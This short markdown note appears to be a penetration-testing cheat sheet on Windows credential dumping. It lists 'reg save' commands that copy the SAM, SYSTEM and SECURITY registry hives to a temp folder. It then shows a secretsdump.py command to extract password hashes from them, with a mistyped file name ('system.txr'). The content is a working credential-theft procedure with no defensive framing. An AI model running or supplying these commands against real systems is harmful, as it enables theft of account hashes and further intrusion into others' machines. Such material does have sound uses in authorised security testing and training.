# SAM SYSTEM SECURITY

```
reg save HKLM\SAM C:\temp\SAM.txt
reg save HKLM\SYSTEM C:\temp\SYSTEM.txt
reg save HKLM\SECURITY C:\temp\SECURITY.txt


```

- Extract from box
- Retrieve the hashes

```
secretsdump.py -sam sam.txt -security security.txt -system system.txr 
```

